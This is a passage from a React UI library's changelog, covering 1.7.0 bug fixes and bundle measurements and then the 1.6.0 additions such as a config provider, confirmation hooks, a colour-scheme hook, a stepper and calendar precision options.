- **`MPImage` silently dropped a caller's `onLoad` for a picture the browser already had** — precisely the case the component exists for. A cached image is `complete` before React attaches anything, so the `load` event has been and gone, and Firefox does not fire it again where Chromium does. `onStateChange` is reported from the `complete` check as well as from the event, so it is now documented as the signal to use and `onLoad` as the passthrough it is. No event is invented to hand the caller one.

- **`MPBox`, `MPFieldset` and `MPForm` now read `MPConfigProvider`'s `size`.** All three took `'md'` as a default parameter, which reads the prop and then stops — so an application that set the ladder once got `lg` controls standing in `md` room, which is the one thing a size ladder exists to prevent. `MPTooltip` and `MPTextLink` are deliberately not on that list: a tooltip drawn at a control's height is a slab, and a link inside a sentence is the size of the sentence.

- **A picker asked for without its glyph could not be opened with a mouse.** `startIcon={null}` is the configuration `floatingLabel` exists for — it is the only way the label ever rests on the trigger's own line — and it was the one configuration where a press did nothing at all.

  The label is what broke it. Pressing the trigger focuses it, the focus is what starts the label rising into the notch, and the label arrived under the pointer before the button came back up. The press therefore went down on the trigger and up on the label, and a press whose two ends disagree is delivered to their nearest common ancestor rather than to either — so the trigger never saw a click. It went unnoticed because all four pickers draw a calendar or a clock, and a glyph pins the label in the notch where it never moves.

  The label is `pointer-events-none` in both states now. Resting, it always was, for a reason that reads across unchanged: it lies over the text the caret goes into, and a click on it has to reach the control so the caret lands where the pointer did. Shrunk, it is on the border line, so a press there now falls through to the control underneath rather than to a label that only ever forwarded focus.

- **The `mono` code theme drew no colours at all.** It reached for `--mp-sys-color-*`, which are the roles a _consumer_ sets and are undefined on a page that has not overridden them; the sheet's own derivations are `--_mp-color-*`. Found while writing `MPTreeView`'s guide lines, which had the same bug and were the visible half of it.

- **`MPStepper` and `MPTimeline` eased the bullet and snapped the line beside it.** Advancing a step drew one event twice: the bullet filled with the accent over 200ms while the connector leaving it and the heading beside it arrived at their new colours in the frame the state changed. A sequence is read across, and the half that snapped was the half that carries the eye to the next step. Both components draw their picture out of `internal/step.ts`, so both inherited the same omission.

  The connector and the title take a shared `STEP_MOTION` now. It lists `border-color` and `color` rather than a blanket `transition-colors`, which would put the bullet table's `background-color` and `box-shadow` on every connector — a line has neither, and a transition naming a property nothing declares is a declaration the browser keeps. The bullet keeps its own wider list and gains `ease-mp-standard`: it had been on the browser's default curve, and two things travelling to the same state on different curves land at different times, which is the disagreement this was meant to remove rather than a second one to introduce.

- **A time picker's column teleported under an arrow key.** `MPTimePicker`'s columns are scrolled by hand, because `scrollIntoView` walks every scrollable ancestor up to the document and the popup has not been positioned when the first reveal fires — which is the "opening a picker jumps the page" bug the function was written to avoid. What it did was assign `scrollTop`, and an assignment lands.

  So a reader holding ArrowDown through sixty minutes was reading a column that jumped every few rows, by exactly the amount needed to bring the next one into view and with nothing saying which way it had gone. On a list of numbers that all look alike, that is the difference between walking down a column and being handed a new one. The column carries `motion-safe:scroll-smooth` now and the scroll goes through `scrollTo`, so the walk glides and a reader who asked for less motion keeps the jump.

  The reveal on **open** deliberately does not glide, and overrides the stylesheet to say so. Opening the picker scrolls three columns to the chosen time at once, and three lists easing into place inside a popup that is itself fading in is three things moving where one thing arrived.

- **A nested grid resolved the outer grid's column count and gutter.** A responsive prop writes only the classes the caller named and the slots are inherited custom properties, so `columns={6}` on an inner grid is one declaration — and above compact the inner grid was reading its parent's. Six columns on a phone and twelve on a laptop, from a grid that was told six at every width. The same for both gutters: an inner `spacing={0}` came out at the outer grid's from 600dp up.

  `.mp-grid` already reset fifteen slots at that boundary so an inner _item_ could not resolve an outer one's `span`; its own three were never in the list. The failure is quieter than the item's — nothing is the wrong width on a phone, where a layout is usually checked, and the count is only wrong at the widths where the outer grid said something different.

- **`MPSpoiler` moved the page twice on the way to being read, and could cut off the button that reads it.** Two separate defects, and both are the same mistake in different clothes: something drawn in one state and not in the other, without the state that lacks it paying for the space.

  A `reversible` sheet mounted its way back out when it opened, so pressing _Reveal_ grew the sheet by a button and a track of padding — 48px — under the reader's own pointer, and pressing _Hide_ shrank it again. The row is drawn from the start now and merely `invisible` and `inert` while the sheet is covered, which is the same pair the covered content itself gets. The cover is over it, so there is no hole to look at.

  And the cover was `position: absolute`, which contributes nothing to a container's height. A sheet covering one short line with two lines of notice and a button was **shorter than its own cover** — 50px of box holding 74.5px of cover — and the sheet clips, so the button was cut off at the bottom edge. The cover is a grid item spanning every row now, and the sheet takes whichever of the two is taller.

  The rule, for anything else in the library with an overlay in it: if the overlay can outgrow what it overlays it is an item and not an `absolute`, and a control that exists in only one state reserves its place in the other.

- **The build never emptied `dist/`, so a deleted module went on being published.** `tsc` only writes. It has no notion of an output file that should no longer exist, and `package.json` ships `dist/` whole — which means a component taken out of `src/` keeps resolving through `material-plus-ui/components/<name>` for every release after the one that removed it, from a file no source has produced since.

  Nothing in the working tree says so, either. The removal is in the diff, the barrel no longer names it, and the only place the truth is written down is a directory that is in `.gitignore`. Every measurement taken off the build inherits it: the `@__PURE__` count is a count of what is in `dist/`, and the bundle figures walk a module graph rooted there.

  `npm run build` now empties the directory before anything writes into it. Its own step at the front rather than a flag on `tsc`, because half of what lands there is not `tsc`'s — the two stylesheets, the ninety-five split sheets, the `"use client"` banners — and what has to be emptied is the directory rather than one compiler's share of it.

- **Eleven modules shipped without `"use client"`, and one of them took a whole site down.** A server component rendering `MPContainer` died with `Attempted to call useMPSize() from the server` — and a page layout that uses `MPContainer` makes that every page of an App Router application. `MPAspectRatio` and `MPAnimateLighting` were the same, and `MPBox`, `MPTypography` and the six `MPAnimate*` components were unmarked beside them, reaching `React.useRef` through Base UI's `useRender` instead.

  It arrived in 1.6.0 and the cause is worth writing down, because it is a judgement rather than a typo. The build marks a module by looking for markup, on the rule that **a module that renders is a client module** — and a component drawn with `useRender` writes no element down at all, so the regular expression never saw one. Those eleven had nothing to fail on until `useMPSize()` and `useMPColor()` gave them a context to read, and then all of them did at once.

  The judgement is made on the imports now: **a module that imports a hook is a module that runs where hooks run**, whatever it looks like from the outside. That also caught `useMPColorScheme`, `useMPReducedMotion` and `useMPWindowClass`, which compose client-only hooks out of `internal/` and were unmarked for a related reason. React's own hooks are still read from React's two builds rather than from the name, because that split is finer than a naming convention — `useCallback`, `useMemo` and `useId` are on the server build too, and a module using only those is not client for it.

  And because a judgement that missed once can miss again, the build now puts the question to `dist/` as well: a shipped module that imports a hook and does not say `"use client"` stops the build, before it can stop somebody else's. A re-export is deliberately not an import — `export … from` is exactly where a boundary belongs, and the barrels are built on it.

- **A chosen `MPRadio` sat half a pixel down and to the right at `sm` and `lg`.** Reported twice by one application's readers, and reproducible on any 1× screen.

  The dot was exactly half the ring at every rung, which is MD3's own proportion. But the ring has a 2dp border and the dot is centred in what is left inside it, so the gap on one side is `(ring − 4 − ring / 2) / 2` — a whole number of pixels only while the ring is a multiple of four. `sm` and `lg` are 18 and 22, the two rungs this library interpolates between MD3's own, and they came to 2.5px and 3.5px. The geometric centre was exact; the browser then rounded it outwards.

  Their fills are 10dp and 12dp now — the next even number, 1dp over half, and on the grid. `xs`, `md` and `xl` are unchanged and still exactly half. `MPCheckbox` needed nothing: its mark is drawn rather than boxed.

- **`MPGridItem` quietly ate a caller's left margin.** `.mp-grid-item` declared `margin-inline-start` for every item in every grid, resolving to `0px` for the ones that had never asked for an offset — and a declaration of nought is still a declaration. These rules are unlayered and a Tailwind utility is inside `@layer utilities`, so unlayered wins whatever the source order is: `<MPGridItem className="m-6">` came out with three sides of its margin and not the fourth, which is about the hardest thing there is to look at and see. The application that reported it found out when a thumbnail sat against the wall of the panel it was padded away from.

  `MPGridItem` writes a `data-mp-offset` attribute when an `offset` was passed, and the rule is `.mp-grid-item[data-mp-offset]` now. The arithmetic is untouched and so is every item that did ask. An explicit `offset={0}` counts as asking — naming the property is asking for it, and nought is what the declaration resolved to anyway.

### The measurements

`npm run measure`, against a build of this release and a build of `446426c` for the baseline — the 1.6.0 source measured with _this_ release's script, so the difference is the change and not the script. It reproduces 1.6.0's published figures, which is the check that says the two are comparable.

| Scenario        | 1.6.0   | 1.7.0    |
| --------------- | ------- | -------- |
| `MPBox`         | 0.4 kB  | 1.7 kB   |
| `MPButton`      | 3.0 kB  | 3.0 kB   |
| `MPTextField`   | 4.4 kB  | 4.5 kB   |
| Five components | 7.5 kB  | 9.0 kB   |
| Ten components  | 11.6 kB | 13.3 kB  |
| Everything      | 81.5 kB | 126.8 kB |

Everything grows by 45.3 kB, and that is the honest headline: this release is 56% more library. Fifty additions, of which ten are charts and nineteen more are components — a chart frame, a calendar scale, an arc builder, five mark shapes and eight palette slots do not come free, and nothing here was made smaller to pay for them.

What matters more is the two rows above it, because almost nobody imports everything. **Ten components move 1.7 kB and five move 1.5 kB**, and neither scenario contains a chart: that growth is the shared vocabulary — `density`, `elevation`, `transition` and `classNames` — reaching components that already existed. `MPButton` does not move at all and `MPTextField` moves a tenth.

`MPBox` is the row that looks alarming and is the one worth reading carefully. It goes from 0.4 kB to 1.7 kB, and all of it is `transition`: the effect tables are read at runtime, so a component that accepts the prop carries all seven effects whether or not a caller passes one. It is paid **once**, not per component — the five- and ten-component bundles measure identically with the prop and without it, because the machinery is shared the moment a second display component is present. Only an application importing one of the seven entirely alone pays anything, and `internal/transition.ts` now carries the measurement so the question is not reopened.

The charts are 45 kB of the 45.3, and they are the reason to reach for the split stylesheet or a subpath import rather than the barrel. A dashboard drawing three chart types pays for three, not for ten.

`everything` also reports **49.7 kB deferred** for the first time, which is not a regression but a disclosure: `MPCodeBlock` fetches its grammars at runtime rather than bundling them, and the figure is what would be in the bundle if it did not. The scenario is measured twice, once with `highlight.js` external and once inlined, and the difference is printed rather than hidden in the total.

The stylesheet grows from 114.9 kB to 144.8 kB, and 16.4 kB to 21.0 kB gzipped. The split sheets go from ninety-five to a hundred and twenty-nine, and the crossover — the point past which the whole sheet is the smaller download — moves from about thirty components to about forty, because the tokens file grew by the chart palette and the sequential ramp while the average component sheet did not.

The suite goes from 1924 tests to 2678. Four hundred and fifty of the new ones are the charts, and the ones worth naming are the ones that would have caught a defect rather than described a behaviour: a stacked band's lower edge measured against the same band drawn alone, a bar's geometry read off `getBBox` rather than off the path commands — a rounded bar's first `h` is the width less two radii, so parsing them compared a rounded bar with a square one — a sideways value label asserted to be inside the plot, and a span's label asserted to be dropped rather than clipped.

## 1.6.0 (2026-08-31)

One shape, found twice.

It started as two additions of a kind — a control that had the answer to a question nobody could put to it — then a report from an application that moved off Material UI, which turned out to be the same hole in twenty more places. The calendar could already draw a grid of months and a grid of years, and there was no way to say "stop there and hand me that". Eight controls were producing keystrokes and focus changes every second they were used, and no prop took delivery of one. A row could be a link but not a router's link; a chip could be pressed but could not be a menu's trigger; a grid item could be six columns wide but not "the rest of the row".

Then the library was audited against MUI, Ant Design, Chakra, Mantine, Radix and PrimeReact — and the finding was the same sentence again, now about **the library talking to itself**. A complete calendar lived in `internal/`. So did a window-class store, a reduced-motion store, a shortcut matcher and the rule for screen-reader-only text. Nine components drew themselves with that last one and no application could reach it. Almost everything in `Added` below is a name being given to something that was already running.

The one genuinely new thing is `MPConfigProvider`, and it is the item that was costing the most — not because it was hard, but because it was costing at **every call site**: a design that runs at `size="sm"` had to say so on several hundred controls, each of them a place it could be forgotten.

Ten defects were found on the way, and finding them is the argument for auditing by _running_ rather than by reading. Four change what an existing page draws and are in `Changed` rather than `Fixed`, because that is the section people read before upgrading:

- `MPTextField` swallowed Enter on every single-line field, so a `<form>` it was dropped into stopped submitting.
- `MPTypography` painted `on-surface` when its own documentation said it inherits.
- A pressable `MPChip` was a `<span>` holding a `<button>`, so it could not be a Base UI trigger.
- An `MPAccordion` panel went on clipping its contents after it had finished opening.

The six in `Fixed` include three that had been shipping in plain sight. **A picker's chosen day was never painted at all** — two independent causes, either one enough on its own. **Base UI was never told which way the page runs**, so a slider's handle sat exactly one handle-width from the value it reported under RTL, at every value. And **forcing a region back to light did nothing**, which the documentation had been promising since the scheme switches were written. Not one of the three was visible in a class name; each took measuring a computed style.

Nothing was renamed and nothing was removed. Every existing prop still means what it meant in 1.5.0.

### Added

- **`MPConfigProvider` — `size`, `color` and `locale` for a whole application.** The gap that was costing the most, because it was costing at every call site: a design that runs at `size="sm"` had to say so on each of several hundred controls, and each of those was a place it could be forgotten.

  ```tsx
  <MPConfigProvider size="sm" color="tertiary" locale="ko">
    <App />
  </MPConfigProvider>
  ```

  The resolution order is **call site → group → provider → Material's own**, so an `MPButtonGroup` still beats the page and a prop still beats everything. Ninety-eight resolution sites across sixty-five components changed from a destructuring default to that chain.

  Two axes and not three. `variant` is deliberately absent: `MPButton` starts `filled`, `MPChip` `outlined`, `MPAlert` `tonal`, `MPAccordion` `outlined` — five answers to five questions about emphasis, and one global value would overwrite all of them with an arbitrary one. `size` and `color` are the only axes where every component starts from the same answer, which is what makes a single default meaningful for them.

  The same rule decides which components read it: **the provider supplies the library's default, not a component's answer.** `MPBadge` keeps `error`, `MPTooltip` keeps `sm`, and `MPDialog`, `MPPill` and `MPShortcut` keep `secondary` — those are decisions rather than unfilled defaults. A prop with no default at all, like `MPSkeleton`'s `color`, is left unset too.

  It also carries `dir`, which is the RTL wiring — see `Fixed` for what was not connected. And it carries `locale` so an application needs one provider rather than two. `MPLocaleProvider` is unchanged and still the narrow one; nesting merges per field, so an inner provider naming only a colour keeps the size from above.

  A note on the implementation, because the first version of it was wrong in a way worth recording: the resolver reads the context **unconditionally**. Written as `prop ?? React.useContext(…)` the context is only read when the prop is absent, so a control handed a `size` on one render and not on the next calls a different number of hooks. React said so out loud in the test run, and the fix was to read first and decide second.

- **`MPPopconfirm`** — the same question `useMPConfirm` asks, kept where the control is.

  The difference between the two is **where the reader's eye is**, and it is a real one. A row of twelve delete buttons is the case for this shape: a modal that covered the table would take away the row the reader was pointing at, and having to re-find it afterwards is how the wrong row gets deleted. A confirmation about the _page_ — leaving with unsaved changes — still wants the modal, because it is not about a thing on the page at all.

  It answers with a callback rather than a promise, which follows from the same difference: this one is written where the button is, so there is already a handler there to put it in. Escape, a press outside and the cancel button are all `onCancel`, on the rule the modal already follows — the safe answer to "are you sure" is no. Opening is not an answer and fires neither handler.

  It is a popover and not a dialog, so it does not trap the focus and a reader can Tab away from the question. That is the trade the shape makes, and it is why the modal is still the one for an answer that has to be given. The labels come from the `confirm` namespace added above, so both components say the same words in the same eighteen languages.

- **`MPImage`** — a picture that says what it is doing.

  A bare `<img>` has three states and shows two of them badly: while it is on its way there is a hole the size of nothing and the page jumps when it lands, and when it fails there is the browser's own broken-image mark, which is different in every browser and belongs to none of them. This draws a placeholder for the first and a `fallback` for the second, and `ratio` reserves the room so that neither one moves the page.

  **The cached case is the one that breaks**, and it is the reason this is a component rather than three lines of `useState` at a call site: an image already in the cache is `complete` _before React attaches anything_, so its `load` event has been and gone. A component that only listened would hold its placeholder over a picture that is fully drawn — on every second page view, which is the view nobody tests because the first one works. `naturalWidth` is what tells the two kinds of `complete` apart.

  `alt` is **required**, for the reason `MPIconButton`'s `label` is: a picture with no text alternative is the most common accessibility defect a library can actually help with, and the help is refusing to compile. `alt=""` is how to say _decoration_.

  `preview` makes the box a button and opens the picture over a scrim — off by default, because one that silently became pressable would be a control nobody declared, and refused outright on a picture that failed. `previewSrc` is what makes a thumbnail worth being one.

  Not a gallery and not a `next/image`: a lightbox that walked between pictures would be a component holding a collection, and `srcset` generation belongs to whatever is serving the file. One new glyph, `broken-image`.

- **`MPStepper` and `MPStep`** — the sequence a reader is _working through_, as opposed to the one `MPTimeline` shows them having finished.

  The two draw the same picture, and now from the same table: the bullet, the connector and the ladder they sit on moved to `internal/step.ts`, because a picture kept by two tables is a picture that drifts the first time one of them is edited alone. What makes them two components is that one is read and the other is pressed — and that a stepper mounts **one panel**, which is the half that matters for a form, since keeping the others would mean hidden fields that still submit.

  `linear` is on by default and going **back** is always allowed. What it refuses is jumping forward past the step the reader has actually got to — the _furthest_ step rather than the current one, so a reader who reached step three and looked back at step one can still return to three. A stepper that only knew `active` would have taken that away from them.

  Three decisions worth naming:

  - **No Next and Back.** What _next_ means is whether the current step validates, and a library that drew those buttons would have to guess that or ask for a validator per step. `onActiveChange` and two `MPButton`s is four lines the caller can read.
  - **`error` is a colour, not a fourth state.** Where a step sits in the run and what happened to it are two questions, and a sequence with a hole in it is one the reader cannot count — so a failed step keeps its place and swaps its accent family.
  - **`optional` takes a node rather than a boolean.** A boolean would mean shipping the word _Optional_ and then translating it into eighteen languages for a label only some applications draw.

  A stepper with no `onActiveChange` is unpressable — a progress indicator for a sequence the application's own buttons drive.

- **`MPConfirmProvider` and `useMPConfirm`** — "are you sure?" as a promise.

  ```tsx
  const sure = await confirm({
    title: 'Delete this project?',
    confirmLabel: 'Delete',
    color: 'error'
  });
  ```

  The dialog was never the hard part. A confirmation needs a piece of open state, a second piece for _what_ is being confirmed, two handlers, and an `MPDialog` kept mounted somewhere it does not belong — per call site. What a caller has at that moment is a click handler, and what they want back is a boolean. It is the trade `useMPSnackbar` already makes, run the other way: a snackbar is something to say, this is something to ask.

  **Every answer that is not the confirm button is `false`** — cancel, Escape, a press outside — and the promise never rejects, so a call site writes one `if` rather than a `try` and a default. `alert()` is the one-button form and resolves `void`: an acknowledgement has nothing to refuse, and a boolean nobody can vary is a value a caller would have to learn to ignore.

  One at a time rather than a queue. A second `confirm()` raised while one is open replaces it and answers the first `false`, because a queue would ask about something the reader has already moved past and the answer to a stale question is not information.

  `color` is not defaulted to `error`, deliberately: most confirmations are not destructive and a red button on every one of them stops being a warning. A new `confirm` namespace carries _Confirm_, _Cancel_ and _OK_ in all eighteen languages — a namespace of its own rather than three more entries in `common`, which is the glyph labels rather than the words on buttons.

  Calling the hook with no provider **throws**. A promise that never settles is the hardest possible way to be told a provider is missing.

- **`useMPColorScheme` and `mpColorSchemeScript`.** The stylesheet has always had the switch — `prefers-color-scheme`, and `data-mp-scheme` for a page that drives it itself — and nothing to drive it _with_. So every application wrote the same three things: a piece of state, a `localStorage` round trip, and a script in the `<head>` to stop the first paint flashing.

  ```tsx
  const { resolved, toggle } = useMPColorScheme();
  ```

  **Three states rather than two**, and the third is the point. `'system'` is the absence of a choice, not a scheme — a reader who has never touched the toggle follows their operating system _as it changes_, which is what a two-state hook stops doing at sunset. `scheme` is what was chosen and `resolved` is what is painted; bind a settings control to the first and draw with the second. `toggle` exists separately because a two-way control cannot express "follow the system", and from `'system'` it goes to the opposite of what is on the screen rather than back to the scheme the reader is already looking at.

  The choice lives in a module-level store, so a header's toggle and a settings screen's radio group are looking at the same thing rather than each holding a `useState` and neither hearing the other. `'system'` **removes** the attribute rather than writing the word, which is how the media query gets its say back. `.dark` is deliberately untouched: it is what a project's own Tailwind keys on, and moving a class this library did not put there is editing somebody else's markup.

  `mpColorSchemeScript()` returns the source for the `<head>`, because a hook runs after the browser has already painted and nothing else can run earlier. It reads the same key, writes the same attribute, does nothing when there is no stored choice, and JSON-encodes the key so one containing a quote cannot end the script early. It returns the source rather than the tag so a page under a strict CSP can add a nonce.

  Storage failing is handled rather than assumed away — it throws in a private window in some browsers and behind some cookie policies. The `typeof localStorage` guard is _inside_ the `try` for a reason worth recording: where a policy blocks storage the global is a throwing getter rather than a missing binding, so `typeof` evaluates it like anything else and a guard outside the `try` threw before the `try` could catch it. A test blocking storage is what found that.

- **`MPVisuallyHidden`.** Text for a screen reader and nobody else, which nine components here were already drawing themselves with — `MPPagination`'s live region, `MPRating`'s radios, `MPShortcut`'s key names, `MPCarousel`'s slide announcement — and which an application putting a bare glyph in a button of its own had no way to reach. The library had the rule and not the name.

  The rule is Tailwind's `sr-only` written out, and it is written out for the reason the stylesheet ships no Preflight: `sr-only` is _generated_, so a project with a Tailwind `prefix` configured generates it under another name and a component that hardcoded it would come out visible on their page. The arbitrary properties survive any prefix.

  `render` takes it to another element — a hidden `<h2>` naming a landmark is the usual reason. Everything else is passed through, `aria-live` included, which is how the components above use it.

- **Four hooks, all of which the library was already running.** `useMPWindowClass`, `useMPReducedMotion`, `useMPShortcut` and `useMPPlatform`, from `material-plus-ui` or from `material-plus-ui/hooks`.

  None of them is new code so much as a name. The window size classes decide how `MPGrid` reflows and where `MPSidebar` collapses; `prefers-reduced-motion` is consulted by all eleven `MPAnimate*` components; the shortcut matcher is what `MPShortcut` draws from and `MPCommandPalette` binds through. A consumer could name any of it in a prop and could not **ask** about any of it — so a page wanting one more decision than a prop covers wrote the breakpoints out again, in numbers that had to match the library's or the layout disagreed with itself at one width.

  `useMPWindowClass` reads the four boundaries through `matchMedia` rather than off `innerWidth`, which is the difference between agreeing with the stylesheet and agreeing with arithmetic: a classic scrollbar is counted by one and not the other, so a 615px window is `medium` to CSS and `compact` to a subtraction. It subscribes to the boundaries rather than to `resize`, so a drag from 500 to 1900 wakes it four times instead of several hundred. Where there is no window it answers its `onServer` argument, `'expanded'` by default — a guess, and an argument because an application usually knows better than the library which way its own first paint should lean.

  `useMPShortcut` takes the spelling `MPShortcut` draws, so `<MPShortcut keys="Mod+K" />` and `useMPShortcut('Mod+K', open)` cannot end up as two different combinations. `preventDefault` is on by default because a page that binds `Mod+K` has said the key is theirs; `ignoreInputs` is off by default because `Mod+K` typed into a search field still means "open the palette", and is there for the bare `/` that would otherwise be taken out of the middle of a sentence.

  `WINDOW_CLASSES` moved out of `MPGrid` on the way, so the grid and the hook read one table.

- **`MPCalendar`, the calendar without the picker in front of it.**

  The grid `MPDatePicker` opens was always the larger half of that component — three views on one footprint, a roving tab stop, arrow keys that step the month at an edge, a header where the month name and the year are each a button into a grid of their own — and there was no way to put it on a page. A booking page that shows the month it is talking about, a dashboard with the calendar beside the list it filters, a form with room for it: in all three the popup is the part that is in the way.

  It is a wrapper rather than a re-export, and the wrapper is the whole of the work. `internal/Calendar` is fully controlled and takes its `labels` already resolved, because the four callers it was written for had each decided those things; a consumer has not, so `MPCalendar` is where the value, the month on screen and the translation are put back. The internal component gave up the `MP` prefix in the process — it belongs to what a consumer can import.

  Three decisions that are not the picker's, each for a reason:

  - **`variant` defaults to `'text'`** and paints no surface at all. A standalone calendar almost always lands somewhere that is already one — a card, a panel, a popover of your own — and a default that painted a second would be a box inside a box in the common case. The other four are the container ladder, and they take the popup's padding table so that a calendar standing alone and the identical calendar inside a picker are not one track apart.
  - **The month on screen stays where the reader left it.** The picker resets it every time the popup opens, because opening says _start again_; a calendar that is always on screen has no such moment, and one that snapped back to July while somebody was reading September would be undoing a navigation they meant. `month` and `onMonthChange` drive it for the cases that want to.
  - **`onValueChange` never hands over `null`.** There is no × on a calendar, and a control that unchose itself on a second press would lose a value to a double-click.

  `autoFocus` is `false` here and `true` inside a picker, which is the difference between the two in one prop: a popup that has just opened is the reader's current business, and a calendar sitting in a page is not.

  Not a range calendar and not an event calendar — the first is `MPDateRangePicker`'s question, and the second wants a per-cell rendering hook that would stop a cell being a 40dp target.

- **`precision` on `MPDatePicker`** — `'day'`, `'month'` or `'year'`. A card's expiry, a fiscal year, the month a report covers: the questions where a day is not something the reader has to give, and where a control that asked for one anyway would be recording an answer nobody meant.

  It stops the calendar by **leaving the finer views out** rather than by refusing them. A month picker opens on the twelve months and has no day grid to reach through, so a press there is the answer instead of a way down; a year picker opens on the years. The view _above_ the one it answers with stays, because that is how the other years are reached — pressing the year on a month picker opens the page of years, and choosing one comes back to the months.

  Everything downstream follows the same word, which is the part worth having in a table:

  |                         | `'day'`         | `'month'`                | `'year'`      |
  | ----------------------- | --------------- | ------------------------ | ------------- |
  | The value               | the day pressed | the **1st** of the month | **1 January** |
  | The trigger, by default | `Jul 15, 2026`  | `July 2026`              | `2026`        |
  | `name` submits          | `2026-07-15`    | `2026-07`                | `2026`        |
  | The footer's shortcut   | Today           | This month               | This year     |

  The value is trimmed to the unit because it stands for the unit: a picker whose trigger says _July 2026_ and whose form submits the 31st is printing one thing and sending another. The time of day survives, exactly as it already did at day precision.

  `minDate` and `maxDate` are read at the precision too, which is the rule the month grid and the year grid were each already spelling out for themselves — `isUnitOutside` in `internal/date.ts` states it once and both now ask it. A minimum of 10 July leaves July pickable on a month picker, because there the bound is about which months exist. `shouldDisableDate` is the one thing that does **not** carry over: it is asked about days, and a rule written about weekends has no answer for "is July available". Inventing one out of the 1st would block whichever months happened to start on a Sunday, so a coarser picker never calls it.

  Two new strings, `thisMonth` and `thisYear`, in the `picker` namespace and in all eighteen translations.

- **`MPControlEventProps`, on the eight controls that could not take an event handler at all.** `onKeyDown`, `onKeyUp`, `onFocus`, `onBlur`, `onClick`, `onDoubleClick` and `onContextMenu`, on `MPTextField`, `MPNumberField`, `MPSelect`, `MPCombobox` and the four date and time pickers.

  Seventy-four of the hundred and fourteen exported prop types already accepted every one of these, by extending `React.ComponentPropsWithoutRef` and spreading the rest onto an element they own. The forty that did not are the same shape of component `className` was missing from in 1.5.0, and for the same reason: a control that draws a box, a label, an input and a supporting line has four elements a handler could land on, and spreading would pick one of them by accident.

  So the rule is written down instead, and it is **the opposite of where a class goes**. A class describes the whole component and lands on its outermost element; an event came from one element and lands on the control that produced it. On an `MPTextField` that means `onKeyDown` is a keystroke that landed in the field and never one that landed on the reveal toggle beside it, and `onFocus` is the input taking focus rather than anything in the row taking it. Each props table names the element.

  The other half is ordering. **Yours runs first**, and a control with its own answer for a key checks `defaultPrevented` before giving it:

  ```tsx
  <MPTextField
    value={draft}
    onChange={setDraft}
    rows={4}
    onSubmit={send} // plain Enter
    onKeyDown={(event) => {
      if (event.key === 'Enter' && (event.metaKey || event.ctrlKey)) {
        event.preventDefault(); // ⌘Enter is yours — and no newline is inserted
        sendAndClose();
      }
    }}
  />
  ```

  A `<div onKeyDown>` wrapped around the control gets the keystroke by bubbling, which is what a caller had to write before. What it cannot do is go first.

  `MPTextField`'s composition rule is unchanged: the Enter that commits a syllable is reported to a caller, because interpreting it is theirs to do, and is still never turned into a submission.

  `MPOtpField` is deliberately not among the eight. It is six inputs rather than one, and a `blur` that fired every time the caret moved between two of its boxes would be reporting something that did not happen.

  `MPDialog` joins them, and it is the one that is not a control. Its props are a closed set rather than a spread, so there was no element a caller could reach at all — a Ctrl+A that belongs to the dialog's own body had to be caught on a wrapper outside the component. The handlers land on the **sheet**, which is where a keystroke inside the dialog arrives by bubbling; the trigger that opened it and the page behind it are both somewhere else. Base UI's own handling of the keys it owns, Escape included, runs alongside rather than being replaced.

- **`span="grow"` on `MPGridItem`.** The one width that is not a number of columns: whatever the row has left after everybody else has taken theirs.

  A thumbnail beside a body of text is the layout it exists for, and the reason a `span` could not express it is that the remainder is only known once the other items in _that_ row have been laid out. `span={3}` and `span={9}` is the same picture right up until the thumbnail's column count changes and the two stop adding up. Two growing items split the remainder equally rather than in proportion to their contents, and it is responsive like any other value — `{ compact: 12, medium: 'grow' }`.

  The arithmetic is a switch rather than a second rule, because a custom property cannot choose between two of those: the width declaration multiplies by `1 - grow`, so a growing item measures nought and is handed the row's remainder by `flex-grow`, which is the only place that remainder is known. A `span` that never mentions `'grow'` emits no extra property, so the common case is the one inline value it always was.

- **`marks` on `MPSlider`.** The ticks on the track, and optionally what is written under them. `true` puts one at every `step`, which is MD3's discrete slider; an array names them instead and is the form that can carry labels — `[{ value: 1990, label: '1990' }, …]` for the decade markings under a year range.

  A tick over the filled part of the track takes the accent's own ink and one over the groove takes `on-surface-variant`, which is the specification's pairing and the reason a tick stays visible as the handle passes it. That needs the current value, so the slider now mirrors it — an uncontrolled slider's value lives inside Base UI, and a tick that could not see it would be drawn in the groove's colour on top of the accent, which is the one place a 3px dot disappears entirely.

  Three limits, all of them stated rather than silent. The boolean form draws nothing past **fifty** ticks, at which point they are a dotted line built out of one DOM node each and say less than no ticks would. A mark outside `min`…`max` is dropped rather than clamped, because two pinned to the same end read as one. And labels are laid out from each tick's centre and are not measured, so two that would collide overlap.

- **`filter` on `MPCombobox`.** Which rows survive the query, in place of the matching the component does on its own — and **`null` turns the filtering off entirely**.

  That is the value the prop exists for. A list fetched per keystroke has been matched by a server that knows things this does not — synonyms, transliteration, the rule that strips a punctuation mark out of a tag before comparing it — and a second pass here can only remove rows that server decided were hits. A row the reader can see the reason for, disappearing as they type the next character, is what that looks like. A function is the middle ground. The row that offers what was typed is exempt either way: its label _is_ the query, so a filter that hid it would be hiding the answer to the question it was asked.

- **`chipVariant` and `chipColor` on `MPCombobox`**, and **`content` on `MPComboboxOption`.**

  The chips in a `multiple` field were `tonal` in `primary` with no way to say otherwise, and a field holding six of those reads as a row of buttons rather than as a value — which is why Material UI's own autocomplete draws them outlined. The defaults are unchanged; there are now two props instead of a stylesheet override.

  `content` is what a row draws when that is more than its label: a thumbnail, a glyph, a second line. It replaces the label **in the popup only** — the input still receives `label` when the row is chosen, the chip still shows `label`, and the filter still matches against it. That is why it is a second prop rather than `label` being loosened to a `ReactNode`: a text input's value is a string, and a row that could not say what its own string is would have nothing to put there.

- **`render` on `MPButton`**, which its own documentation had been recommending since 1.0 and which `MPButtonProps` did not have. A link wearing a button is what it is for, and it is three props rather than one:

  ```tsx
  <MPButton render={<a href="/pricing" />} nativeButton={false} role="link">
    Pricing
  </MPButton>
  ```

  `nativeButton` is Base UI's, passed through, and `role` puts back the one thing it then assumes: `false` is taken to mean the element is _acting_ as a button, so Base UI gives it `role="button"` to say so. For an anchor that is one assumption too many, and without the third prop the link is announced as a button — exactly the lie the component's "no `href`" rule exists to prevent. The rule's own paragraph now spells all three out instead of pointing at a prop that was not there.

- **`render`, `target` and `rel` on `MPListItem` and `MPBottomNavigationItem`.** Both drew a plain `<a>` with no way to reach it, so a Next or React Router application could not have a client-side navigation or a prefetch on a row, and an external link could not open in a new tab without being turned into a button.

